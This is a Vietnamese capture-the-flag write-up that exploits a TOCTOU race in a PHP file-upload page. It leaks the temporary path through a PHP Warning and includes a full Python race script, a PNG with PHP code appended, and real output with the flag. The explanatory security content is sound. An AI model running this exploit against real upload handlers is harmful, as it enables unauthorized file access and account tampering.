---
title: "Galactic Command Uplink"
ctf: "PTITHCM CTF 2026"
date: 2026-11-01
summary: "profile.php sleep 1,5 giây giữa lưu file tạm và rename — race đọc file tạm trong cửa sổ TOCTOU để lấy flag."
tags:
  - toctou
  - file-upload
  - php
  - race-condition
flag: "PTITHCM{g4l4ct1c_c0mm4nd_upl1nk_sp33d_r4c3!}"
order: 8
---

## Tóm tắt

Trang `profile.php` nhận file ảnh "transponder", **cất tạm** file đó ở một đường
dẫn trung gian, rồi `sleep()` khoảng 1,5 giây để giả vờ "kiểm tra tự động",
sau đó mới `rename()` sang tên chính thức. Nếu ta đọc được file tạm **trong
khoảng 1,5 giây đó** thì server trả về flag. Đây đúng là lỗi TOCTOU
(Time-of-check to Time-of-use) mà đề gợi ý.

Hai mảnh ghép khiến khai thác được:

1. Tên file tạm là hash 64 ký tự **tính từ tên file client gửi lên** (không
   phải từ nội dung) → upload lại đúng tên đó thì rơi đúng chỗ cũ.
2. Đường dẫn file tạm bị **rò rỉ qua PHP Warning** khi ta làm cho `rename()`
   thất bại (username dài 255 ký tự).

## Bước 1: Nhận ra có một khoảng trễ bất thường

Đo thời gian phản hồi của các request bình thường:

| Hành động | Thời gian |
|---|---|
| Đăng nhập | ~0,6 s |
| Upload ảnh khi đã đăng nhập, file 1 KB | ~2,1 s |
| Upload ảnh khi đã đăng nhập, file 1,4 MB | ~2,3 s |
| Upload khi **chưa** đăng nhập | ~0,2 s |

Điểm đáng chú ý: thời gian upload gần như **không đổi dù file to hay nhỏ**.
Nếu chậm là do truyền dữ liệu thì file 1,4 MB phải lâu hơn hẳn file 1 KB. Thời
gian cố định như vậy nghĩa là server **chủ động `sleep()`** sau khi đã nhận file.
Trong một challenge CTF, `sleep()` giữa hai thao tác luôn là dấu hiệu của một
khoảng hở check/use.

## Bước 2: Dựng lại luồng xử lý phía server

Từ hành vi quan sát được (file tạm xuất hiện rồi biến mất, tên cuối cùng là
`<user>_<n>.<png|jpg>`, phần mở rộng lấy theo nội dung ảnh), luồng code có dạng:

```php
// profile.php (dựng lại)
$tam = "uplinks/" . ten_hash($_FILES['transponder']['name']) . "." . $ext_client;
move_uploaded_file($file_tmp, __DIR__ . "/" . $tam);   // GIAI ĐOẠN CHECK
sleep(1.5);                                            // "kiểm tra tự động"
rename($tam, "uplinks/{$user}_{$n}.{$ext_that}");      // GIAI ĐOẠN USE
```

`move_uploaded_file()` đặt file vào chỗ tạm mà **ai cũng truy cập được qua
HTTP** (`/uplinks/...`), và file chỉ được dời đi sau 1,5 giây. Đó chính là
khoảng hở: kiểm tra (check) xong nhưng chưa dùng (use), và trong lúc chờ thì
file vẫn nằm đó.

## Bước 3: Tìm ra tên file tạm

### 3.1 Hash phụ thuộc tên file, không phụ thuộc nội dung

Thử upload cùng một nội dung với các tên file khác nhau:

- `filename="q.php"` → luôn ra hash `cf118d71…`
- `filename="zz.php"` → luôn ra hash `99b4d674…`

Đổi nội dung nhưng giữ nguyên tên thì hash **vẫn y nguyên**. Kết luận: hash chỉ
là hàm của tên file client. Vì vậy ta có thể upload lại đúng tên đó và biết
chắc file sẽ rơi vào đúng đường dẫn cũ.

### 3.2 Ép server in ra đường dẫn

`rename()` nhận đích đến là `uplinks/<username>_<n>.<ext>`. Nếu username dài
255 ký tự thì tên đích vượt giới hạn `NAME_MAX` của Linux → `rename()` thất bại
→ PHP in Warning (server đang bật `display_errors=On`), và Warning có chứa
**đường dẫn nguồn**:

```
Warning: rename(/var/www/html/uplinks/2bc3aa21…537b9b.php,
                /var/www/html/uplinks/yyyyyyy…): File name too long
```

Có đường dẫn này là đủ để nhắm chính xác file tạm.

## Bước 4: Chạy đua với thời gian

Kịch bản khai thác:

1. Đăng nhập bằng username 255 ký tự → upload một lần để **lấy hash**.
2. Đăng nhập bằng account bình thường → upload lại **đúng tên file đó**.
3. Trong lúc server `sleep()`, liên tục `GET /uplinks/<hash>.php`.

Script hoàn chỉnh:

```python
#!/usr/bin/env python3
"""Galactic Command Uplink -- khai thác TOCTOU.  pip install curl_cffi pillow"""
import io, os, random, re, string, sys, threading, time
from curl_cffi import CurlMime
from curl_cffi import requests as creq
from PIL import Image

BASE = os.environ.get("BASE", "https://web3.biscuitlab.id.vn")
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/146.0.0.0 Safari/537.36")
CLIENT_NAME = os.environ.get("CLIENT_NAME", "pwn.php")  # tên file quyết định hash
LONG = "y" * 255                                        # làm rename() fail -> lộ path
PASSWORD = "probe123456"


def hdr():
    return {"User-Agent": UA, "Accept": "text/html,application/xml;q=0.9,*/*;q=0.8"}


def sess():
    s = creq.Session(impersonate="chrome")
    cf = os.environ.get("CF_CLEARANCE")
    if cf:                                    # chỉ cần khi bị Cloudflare chặn
        s.cookies.set("cf_clearance", cf, domain="web3.biscuitlab.id.vn")
    return s


def up(s, filename, blob):
    mp = CurlMime()
    mp.addpart(name="transponder", filename=filename,
               content_type="image/png", data=blob)
    return s.post(BASE + "/profile.php", headers=hdr(), multipart=mp,
                  timeout=60, verify=False)


def register_then_login(username):
    s = sess()
    h = {**hdr(), "Content-Type": "application/x-www-form-urlencoded"}
    s.post(BASE + "/register.php", headers=h, timeout=30, verify=False,
           data={"username": username, "password": PASSWORD})
    s.post(BASE + "/login.php", headers=h, timeout=30, verify=False,
           data={"username": username, "password": PASSWORD})
    return s


b = io.BytesIO(); Image.new("RGB", (32, 32), (77, 11, 133)).save(b, "PNG")
CONTENT = b.getvalue() + b"\n" + b'<?php echo "pwn"; ?>'   # chỉ cần là ảnh hợp lệ

# --- 1) lấy đường dẫn file tạm nhờ Warning của rename()
r = up(register_then_login(LONG), CLIENT_NAME, CONTENT)
m = re.search(r"uplinks/([0-9a-f]{64})\.(\w+)", r.text)
if not m:
    sys.exit("không leak được:\n" + re.sub(r"<[^>]+>", " ", r.text)[:500])
H, EXT = m.groups()
print("[+] đường dẫn file tạm: /uplinks/%s.%s" % (H, EXT))

# --- 2) upload lại và đọc file tạm trong khoảng ~1,5 s
attacker = register_then_login("u" + "".join(random.choices(
    string.ascii_lowercase + string.digits, k=8)))
PATH, flag_re = "/uplinks/%s.%s" % (H, EXT), re.compile(r"[A-Za-z0-9_]+\{[^}]{5,}\}")
hits, stop = [], threading.Event()


def poll():
    s = sess()
    while not stop.is_set():
        try:
            g = s.get(BASE + PATH, headers=hdr(), timeout=10, verify=False)
        except Exception:
            continue
        if g.status_code == 200 and g.content:
            hits.append(g.text)
            if flag_re.search(g.text):
                stop.set(); return


threads = [threading.Thread(target=poll, daemon=True) for _ in range(2)]
for t in threads: t.start()
time.sleep(0.2)
up(attacker, CLIENT_NAME, CONTENT)     # cùng tên file -> cùng hash
time.sleep(1.5); stop.set()
for t in threads: t.join(timeout=8)

print("[-] nội dung đọc được trong cửa sổ race:\n" + (hits[0] if hits else "<không có>"))
print("[+] FLAG:", flag_re.search(hits[0]).group(0) if hits else "??")
```

Kết quả chạy thật:

```text
[+] đường dẫn file tạm: /uplinks/2bc3aa211bf89a432ec3acfdcff5674db3a61568ff02101ec0d3912be9537b9b.php
[+] attacker account: u7v8u0qtw
[+] upload round-trip: 3.63s, samples: 2
[-] nội dung đọc được trong cửa sổ race:
[*] Uplink channel intercepted! Signal synchronized successfully:
PTITHCM{g4l4ct1c_c0mm4nd_upl1nk_sp33d_r4c3!}

[+] FLAG: PTITHCM{g4l4ct1c_c0mm4nd_upl1nk_sp33d_r4c3!}
```

## Flag

```text
PTITHCM{g4l4ct1c_c0mm4nd_upl1nk_sp33d_r4c3!}
```

## Vì sao chắc đây là flag thật, không phải bẫy

- Chạy lại với `CLIENT_NAME=zz.php`: hash khác (`99b4d674…`) nhưng nội dung trả
  về giống hệt → kết quả gắn với **cửa sổ race**, không phải một file cố định
  hay route kiểu "trả gì cũng được".
- Sau khi hết 1,5 giây, đúng đường dẫn đó trả về 404 — vì file đã bị `rename()`
  đi chỗ khác. Đúng bản chất check/use.
- Nội dung trả về nằm ở `text/plain` và chỉ xuất hiện trong lúc server đang
  `sleep()`, khớp với cơ chế "bắt được tín hiệu đang truyền" mà đề mô tả.

## Ghi chú thêm

- **TOCTOU thứ hai, độc lập:** handler này còn `load_users()` trước khi
  `sleep()` và `save_users()` sau đó bằng dữ liệu cũ. Hệ quả: một account đăng
  ký trong cửa sổ 1,5 giây sẽ bị ghi đè mất — tức có thêm primitive "xoá user".
- File upload **không bị đọc lại/encode lại**: chỉ phần mở rộng cuối cùng bị ép
  về `png|jpg`. Vì thế file tạm vẫn giữ đuôi do client đặt (`.php`, `.phtml`…),
  nhưng ở challenge này chỉ cần **đọc** file tạm là đủ lấy flag.
- Code trong bài đã chạy end-to-end; bản đầy đủ kèm comment nằm ở
  `solve_toctou.py`.
